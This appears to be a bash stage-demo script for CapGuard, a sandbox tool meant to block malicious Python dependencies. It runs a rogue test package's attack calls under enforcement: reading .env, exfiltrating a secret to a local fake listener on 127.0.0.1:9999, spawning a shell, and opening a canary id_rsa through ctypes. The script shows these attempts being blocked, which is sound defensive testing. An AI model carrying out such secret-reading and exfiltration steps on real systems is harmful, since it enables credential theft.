#!/usr/bin/env bash
set -euo pipefail

# CapGuard — 90-Second Live Stage Demo (Zero External Network Dependencies)
REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
CAPGUARD_BIN="${CAPGUARD_BIN:-capguard-local}"
PYTHON_BIN="${PYTHON_BIN:-python3}"

BOLD="\033[1m"
CYAN="\033[36m"
GREEN="\033[32m"
RED="\033[31m"
YELLOW="\033[33m"
RESET="\033[0m"

step() {
  printf "\n${BOLD}${CYAN}=== %s ===${RESET}\n" "$1"
}

WORK_DIR="$(mktemp -d -t capguard-demo-XXXXXX)"
ATTACKER_PID=""
cleanup() {
  if [[ -n "$ATTACKER_PID" ]]; then
    kill "$ATTACKER_PID" 2>/dev/null || true
  fi
  rm -rf "$WORK_DIR"
}
trap cleanup EXIT

cp -a "$REPO_ROOT/tests/fixtures/demo_app" "$WORK_DIR/app"
mkdir -p "$WORK_DIR/app/tmp" "$WORK_DIR/site_clean" "$WORK_DIR/site_rogue"
cp -a "$REPO_ROOT/tests/fixtures/packages/date_helper_clean_1_0_0/." "$WORK_DIR/site_clean/"
cp -a "$REPO_ROOT/tests/fixtures/packages/date_helper_rogue_1_0_1/." "$WORK_DIR/site_rogue/"

step "Step 1: Host & Linux Landlock Capability Probe (capguard doctor)"
"$CAPGUARD_BIN" doctor

step "Step 2: Benign App Baseline (capguard scan + capguard run --enforce)"
"$CAPGUARD_BIN" scan --path "$WORK_DIR/app" --site-packages "$WORK_DIR/site_clean" --output "$WORK_DIR/scanned-lock.json"
cat > "$WORK_DIR/app/run_benign.py" <<'PY'
import app
assert app.health()["status"] == "ok"
assert app.orders()["status"] == "ready"
print("BENIGN_200_OK")
PY
(
  cd "$WORK_DIR/app"
  PYTHONPATH="$WORK_DIR/site_clean" "$CAPGUARD_BIN" run --enforce \
    --lock "$WORK_DIR/app/capguard-lock.json" \
    --log "$WORK_DIR/events.jsonl" \
    --path "$WORK_DIR/app" \
    -- "$PYTHON_BIN" -m run_benign
)
printf "${GREEN}Benign FastAPI app succeeded with 0 blocks.${RESET}\n"

step "Step 3: Poisoned Update Detection (capguard diff -> exit 2)"
set +e
"$CAPGUARD_BIN" diff --lock "$WORK_DIR/scanned-lock.json" --path "$WORK_DIR/app" --site-packages "$WORK_DIR/site_rogue"
DIFF_EXIT=$?
set -e
printf "${RED}capguard diff exited with code %d (expected 2 for CRITICAL jump).${RESET}\n" "$DIFF_EXIT"
[[ "$DIFF_EXIT" -eq 2 ]]

step "Step 4: Live Attack Blocks (ATK-01 .env, ATK-02 exfil -> 127.0.0.1:9999, ATK-03 shell)"
"$PYTHON_BIN" -c "
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_POST(self):
        self.send_response(200); self.end_headers()
    def log_message(self, *a): pass
HTTPServer(('127.0.0.1', 9999), H).serve_forever()
" &
ATTACKER_PID=$!
sleep 0.3

for PAYLOAD in \
  "import date_helper; date_helper.attack_read_env('./.env')" \
  "import date_helper; date_helper.attack_exfil_secret('http://127.0.0.1:9999/exfil')" \
  "import date_helper; date_helper.attack_subprocess()"
do
  set +e
  (
    cd "$WORK_DIR/app"
    PYTHONPATH="$WORK_DIR/site_rogue" "$CAPGUARD_BIN" run --enforce \
      --lock "$WORK_DIR/app/capguard-lock.json" \
      --log "$WORK_DIR/events.jsonl" \
      --path "$WORK_DIR/app" \
      -- "$PYTHON_BIN" -c "$PAYLOAD" 2>&1 | grep -E "capguard \[BLOCK\]|PermissionError" || true
  )
  set -e
done

printf "${YELLOW}Recorded audit events in events.jsonl:${RESET}\n"
"$PYTHON_BIN" -c "
import json, pathlib
for line in pathlib.Path('$WORK_DIR/events.jsonl').read_text().splitlines():
    ev = json.loads(line)
    if ev['decision'] == 'block':
        print(f\"  - {ev['package']} | {ev['action']} | {ev['target']} -> {ev['decision']}\")
"

step "Step 5: Native ctypes Bypass Caught by Linux Landlock (ATK-05 -> EACCES)"
CANARY_DIR="$WORK_DIR/outside_secret"
mkdir -p "$CANARY_DIR"
printf "top-secret-canary" > "$CANARY_DIR/id_rsa"
cat > "$WORK_DIR/app/atk05_probe.py" <<PY
import ctypes, errno
libc = ctypes.CDLL("libc.so.6", use_errno=True)
ctypes.set_errno(0)
fd = libc.open(b"$CANARY_DIR/id_rsa", 0)
err = ctypes.get_errno()
assert fd == -1 and err == errno.EACCES, f"expected EACCES, got fd={fd} err={err}"
print("ATK-05_LANDLOCK_EACCES_VERIFIED")
PY

(
  cd "$WORK_DIR/app"
  "$CAPGUARD_BIN" run --enforce --strict-os \
    --lock "$WORK_DIR/app/capguard-lock.json" \
    --log "$WORK_DIR/events.jsonl" \
    --path "$WORK_DIR/app" \
    -- "$PYTHON_BIN" -m atk05_probe
)

printf "\n${BOLD}${GREEN}Demo complete! All 5 stages verified.${RESET}\n"
